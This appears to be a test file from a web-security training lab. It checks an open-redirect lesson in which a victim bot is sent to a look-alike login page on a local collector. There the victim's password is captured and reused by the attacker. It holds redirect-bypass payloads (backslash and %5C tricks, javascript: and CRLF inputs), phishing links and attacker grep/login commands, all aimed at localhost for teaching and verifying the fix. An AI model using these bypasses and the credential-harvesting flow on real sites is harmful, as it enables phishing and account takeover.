// A01 open-redirect: the portal's sign-in honours `?next=`, so a link to an invoice survives the
// sign-in detour. The attacker mails Erik a real portal link whose `next` is her look-alike on the
// collector: he signs in on the real portal, lands on "Your session timed out", types his password
// again, and the look-alike sends him back to his real invoices. The naive fix allows only paths that
// start with `/` and not `//`, but to the URL parser `/\host` is `//host` (plan R5: the lesson writes the
// backslash as `%5C`). The fixed portal allows only a short path of its own under the mode's base.
import { afterEach, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, clearCollector, closeTraceCursors, collectorLog, demoFences, inAttacker, portalBase, portalSql, postForm, presenterApi, resetA01Portal, traceCursor } from "./helpers.ts";

const ID = "open-redirect";
const LESSON = "A01/open-redirect/phishing.md";
const base = (mode: string) => portalBase(ID, mode);
const COLLECTOR_HOST = new URL(ORIGINS.collector).host;
const ERIK = { customer: "erik.lund", secret: "lingonberry-2021" }; // secret-scan:allow
const lookAlike = (mode: string) => `${ORIGINS.collector}/phish/portal/${mode}`;
/** The look-alike, as the naive bypass writes it after Express has decoded `%5C`. */
const backslashed = (mode: string) => `/\\${COLLECTOR_HOST}/phish/portal/${mode}`;
const phished = (mode: string) => new RegExp(`POST /phish/portal/${mode} customer=erik\\.lund&secret=lingonberry-2021$`, "m");

beforeEach(async () => {
  await resetA01Portal();
  await clearCollector();
});
afterEach(closeTraceCursors);

/** Erik's sign-in with `next`, as the login form posts it (its hidden field holds the query's value). */
const signIn = (mode: string, next: string) => postForm(`${base(mode)}/login`, { ...ERIK, next });

/** The note the sign-in writes for the redirect, after `cur`. */
const redirectNote = async (mode: string, value: string) => {
  const cur = await traceCursor(ID, "portal", mode);
  return { cur, wait: () => cur.next((e) => e["mode"] === mode && e["kind"] === "note" && e["detail"] === `redirect to: ${value}`) };
};

test("vulnerable: the sign-in answers 303 to the attacker's page", async () => {
  const note = await redirectNote("vulnerable", lookAlike("vulnerable"));
  const r = await signIn("vulnerable", lookAlike("vulnerable"));
  assert.equal(r.status, 303, r.text);
  assert.equal(r.location, "http://127.0.0.1:8091/phish/portal/vulnerable");
  await note.wait();
  // Without `next`, the sign-in lands on his invoices as before.
  assert.equal((await signIn("vulnerable", "")).location, "invoices");
});

test("the login page carries next in its form, escaped", async () => {
  const res = await fetch(`${base("naive")}/login?next=${encodeURIComponent(backslashed("naive"))}`);
  const page = await res.text();
  assert.ok(page.includes(`<input type="hidden" name="next" value="${backslashed("naive")}">`), page);
  const quoted = await (await fetch(`${base("vulnerable")}/login?next=${encodeURIComponent('"><b>x')}`)).text();
  assert.ok(quoted.includes('value="&quot;&gt;&lt;b&gt;x"'), quoted);
});

test("naive: an absolute URL is ignored, but /\\ passes the check", async () => {
  const ignored = await signIn("naive", lookAlike("naive"));
  assert.equal(ignored.status, 303);
  assert.equal(ignored.location, "invoices", "not a path: he lands on his invoices");
  assert.equal((await signIn("naive", `//${COLLECTOR_HOST}/phish/portal/naive`)).location, "invoices", "// is refused");
  const note = await redirectNote("naive", backslashed("naive"));
  const r = await signIn("naive", backslashed("naive"));
  assert.equal(r.status, 303, r.text);
  assert.equal(r.location, "/\\127.0.0.1:8091/phish/portal/naive");
  await note.wait();
});

test("/\\ resolves to the attacker's origin", async () => {
  const r = await signIn("naive", backslashed("naive"));
  const resolved = new URL(r.location, `${base("naive")}/login`);
  assert.equal(resolved.origin, ORIGINS.collector);
  assert.equal(resolved.href, lookAlike("naive"));
});

test("fixed: anything but a portal path lands on invoices", async () => {
  // A path of the portal's own, under the mode's base, is kept as it is.
  for (const next of ["invoices", "admin", "reset"]) assert.equal((await signIn("fixed", next)).location, next, next);
  for (const next of [
    lookAlike("fixed"),
    `//${COLLECTOR_HOST}/phish/portal/fixed`,
    backslashed("fixed"),
    `\\\\${COLLECTOR_HOST}/x`,
    `/\t/${COLLECTOR_HOST}/x`,
    `%2F%2F${COLLECTOR_HOST}/x`,
    `%5C${COLLECTOR_HOST}/x`,
    `http:${COLLECTOR_HOST}`,
    `HTTP://${COLLECTOR_HOST}/`,
    "javascript:alert(1)",
    "data:text/html,x",
    "/v/open-redirect/fixed/invoices",
    "/invoices",
    "../vulnerable/invoices",
    "invoices/../../../x",
    "invoices\r\nX: y",
    "invoices\u0000",
    "in\tvoices",
    " invoices",
    "invoices?x=1",
    "invoices#x",
    "a".repeat(65),
  ]) {
    const r = await signIn("fixed", next);
    assert.equal(r.status, 303, JSON.stringify(next));
    assert.equal(r.location, "invoices", JSON.stringify(next));
  }
});

/** Has the victim bot (Erik) follow the lesson's n-th victim-bot fence's link; returns its run. */
async function botRun(mode: string, index: number): Promise<{ ok: boolean; log: string[] }> {
  const r = await presenterApi("/api/victim/run", { variant: ID, mode, step: 2, index });
  assert.equal(r.status, 200, r.text);
  return JSON.parse(r.text) as { ok: boolean; log: string[] };
}

test("the bot is phished in Chromium: he signs in again on the look-alike and lands on his invoices", { timeout: 90_000 }, async () => {
  const result = await botRun("vulnerable", 0);
  assert.equal(result.ok, true, JSON.stringify(result));
  assert.deepEqual(result.log, [
    `signed in → ${lookAlike("vulnerable")}`,
    `signed in again → ${ORIGINS.portal}/v/open-redirect/vulnerable/invoices`,
  ]);
  assert.match(await collectorLog(), phished("vulnerable"));
});

// The lesson keeps one victim-bot run, Vulnerable's plain link; the browser spec plays the backslash
// link in Chromium on Naive (phished) and Fixed (stays on the portal).
test("naive and fixed: the bot's plain link stays on the portal and the collector gets nothing", { timeout: 120_000 }, async () => {
  for (const mode of ["naive", "fixed"]) {
    const result = await botRun(mode, 0);
    assert.equal(result.ok, true, JSON.stringify(result));
    assert.deepEqual(result.log, [`signed in → ${ORIGINS.portal}/v/open-redirect/${mode}/invoices`], mode);
  }
  assert.doesNotMatch(await collectorLog(), /\/phish\//);
});

test("the bot's failed sign-in fails the run before anything is logged as signed in", { timeout: 90_000 }, async () => {
  await portalSql("UPDATE customers SET password_hash = crypt('taken-over-or', gen_salt('bf', 8)) WHERE username = 'erik.lund'");
  const result = await botRun("vulnerable", 0);
  assert.equal(result.ok, false, JSON.stringify(result));
  assert.deepEqual(result.log, ["failed: Erik's sign-in failed — reset the portal"]);
  assert.doesNotMatch(await collectorLog(), /\/phish\//);
});

test("the lesson's fences sign the attacker in as Erik", { timeout: 120_000 }, async () => {
  assert.deepEqual(await demoFences(LESSON, "victim-link"), [
    `login?next=http://${COLLECTOR_HOST}/phish/portal/vulnerable`,
    `login?next=http://${COLLECTOR_HOST}/phish/portal/naive`,
    `login?next=/%5C${COLLECTOR_HOST}/phish/portal/naive`,
    `login?next=http://${COLLECTOR_HOST}/phish/portal/fixed`,
    `login?next=/%5C${COLLECTOR_HOST}/phish/portal/fixed`,
  ]);
  assert.deepEqual(await demoFences(LESSON, "victim-bot"), [`erik-follows-portal-link login?next=http://${COLLECTOR_HOST}/phish/portal/vulnerable`], "one bot run, Vulnerable's");
  // Erik signs in twice in the Victim pane, on Vulnerable and on Naive's backslash link: the real sign-in, then the look-alike's form.
  assert.deepEqual(await demoFences(LESSON, "victim"), Array(4).fill(["erik.lund", "lingonberry-2021"]).flat());
  const terminal = await demoFences(LESSON);
  assert.deepEqual(terminal, [
    "grep 'POST /phish' ~/collector.log | tail -1",
    "/opt/tools/portal-login.py open-redirect/vulnerable erik.lund lingonberry-2021 --jar ~/erik-vulnerable.jar",
    "grep 'POST /phish/portal/naive' ~/collector.log | tail -1",
    "grep 'POST /phish/portal/fixed' ~/collector.log",
  ]);

  // Vulnerable: the bot is phished, the attacker reads the password and signs in with it.
  assert.equal((await botRun("vulnerable", 0)).ok, true);
  const loot = await inAttacker([terminal[0]!]);
  assert.match(loot.stdout, phished("vulnerable"));
  const login = await inAttacker([terminal[1]!]);
  assert.equal(login.code, 0, login.stderr);
  assert.equal(login.stdout.trim(), "erik.lund: 303 -> /v/open-redirect/vulnerable/invoices  (~/erik-vulnerable.jar: nordvik_portal_session)");

  // Naive: the backslash link sends the sign-in to the look-alike, whose form posts the password; the same grep shows it.
  const naive = await signIn("naive", backslashed("naive"));
  assert.equal(naive.location, backslashed("naive"));
  assert.equal((await postForm(lookAlike("naive"), ERIK)).status, 303, "the look-alike takes the password and sends him on");
  assert.match((await inAttacker([terminal[2]!])).stdout, phished("naive"));

  // Fixed: the backslash link lands on invoices, and its own grep prints nothing (grep exits 1).
  assert.equal((await signIn("fixed", backslashed("fixed"))).location, "invoices");
  const fixed = await inAttacker([terminal[3]!]);
  assert.equal(fixed.code, 1, fixed.stdout);
  assert.equal(fixed.stdout, "");
});
